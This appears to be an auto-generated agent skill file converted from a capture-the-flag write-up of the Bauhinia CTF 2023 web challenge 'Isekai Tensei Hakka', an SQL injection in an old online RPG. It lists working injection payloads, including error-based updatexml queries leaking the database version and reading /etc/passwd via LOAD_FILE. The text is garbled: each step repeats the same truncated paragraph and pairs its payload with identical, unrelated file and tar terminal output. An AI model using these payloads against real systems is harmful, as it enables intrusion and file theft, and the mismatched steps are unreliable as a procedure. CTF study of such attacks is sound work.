---
id: challenge-isekai-tensei-hakka-fafe4f
name: Isekai Tensei Hakka
description: 1 solve / 500 points Author: ozetta Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★
category: web
triggers: [isekai tensei hakka, sql_injection, bauhinia ctf 2023, isekai, tensei, hakka]
tools: [python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-1b53d39aafe9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Isekai Tensei Hakka

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-1b53d39aafe9.json` (`TECH-12FCB7CE052A08E2`)
**Source validation:** `imported`

## When to use

- Isekai Tensei Hakka
- sql_injection
- Bauhinia CTF 2023

## Steps

### 1. Enumeration

Home page: Right off the bat, I saw the bottom-left corner's copyright text: "Online FF Battle - WOG V3 Copyright (C) ETERNAL". After some digging, it seems like this online RPG game (幻想戰爭Online) is dead and no longer be maintained? Anyway, before you login to your character, you have to create a new one first (創造新角色): After created, we can play the RPG game. In this challenge, we can download a file: Hmm... It seems like we downloaded the file is the source code of this online RPG game. After r Documented artifact: adds=--+-&f=shop&act=buy&temp_id=0

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:47(HKT)] └> file isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz: gzip compressed data, was "wog3.tar", last modified: Tue Mar 7 03:08:40 2023, max speed, from FAT filesystem (MS-DOS, OS/2, NT), original size modulo 2^32 2115072 ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:49(HKT)] └> tar xf isekai-t

### 2. Enumeration (command 2)

Home page: Right off the bat, I saw the bottom-left corner's copyright text: "Online FF Battle - WOG V3 Copyright (C) ETERNAL". After some digging, it seems like this online RPG game (幻想戰爭Online) is dead and no longer be maintained? Anyway, before you login to your character, you have to create a new one first (創造新角色): After created, we can play the RPG game. In this challenge, we can download a file: Hmm... It seems like we downloaded the file is the source code of this online RPG game. After r Documented artifact: adds=1+and+updatexml(null,concat(0x0a,version()),null)--+-&f=shop&act=buy&temp_id=0

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:47(HKT)] └> file isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz: gzip compressed data, was "wog3.tar", last modified: Tue Mar 7 03:08:40 2023, max speed, from FAT filesystem (MS-DOS, OS/2, NT), original size modulo 2^32 2115072 ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:49(HKT)] └> tar xf isekai-t

### 3. Enumeration (command 3)

Home page: Right off the bat, I saw the bottom-left corner's copyright text: "Online FF Battle - WOG V3 Copyright (C) ETERNAL". After some digging, it seems like this online RPG game (幻想戰爭Online) is dead and no longer be maintained? Anyway, before you login to your character, you have to create a new one first (創造新角色): After created, we can play the RPG game. In this challenge, we can download a file: Hmm... It seems like we downloaded the file is the source code of this online RPG game. After r Documented artifact: adds=1+and+updatexml(null,concat(0x0a,(select+LOAD_FILE('/etc/passwd'))),null)--+-&f=shop&act=buy&temp_id=0

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:47(HKT)] └> file isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz isekai-tensei-hakka_315736d206849cd686a590965dbd3bc6.tar.gz: gzip compressed data, was "wog3.tar", last modified: Tue Mar 7 03:08:40 2023, max speed, from FAT filesystem (MS-DOS, OS/2, NT), original size modulo 2^32 2115072 ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Isekai-Tensei-Hakka)-[2023.08.21|10:58:49(HKT)] └> tar xf isekai-t

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
